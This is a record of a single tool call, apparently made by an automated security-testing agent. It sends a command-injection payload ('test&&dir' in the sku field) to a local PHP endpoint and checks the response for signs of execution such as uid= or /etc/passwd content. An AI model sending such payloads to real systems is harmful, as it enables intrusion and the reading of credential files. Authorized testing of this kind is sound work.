# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 or 302 returned; check response body for command execution results like uid=, root, www-data, or /etc/passwd content","directly_call_identifier":"test_sku_add_cmdi_and_or","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"sku=test%26%26dir\u0026name=test\u0026description=test","content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"}}
```

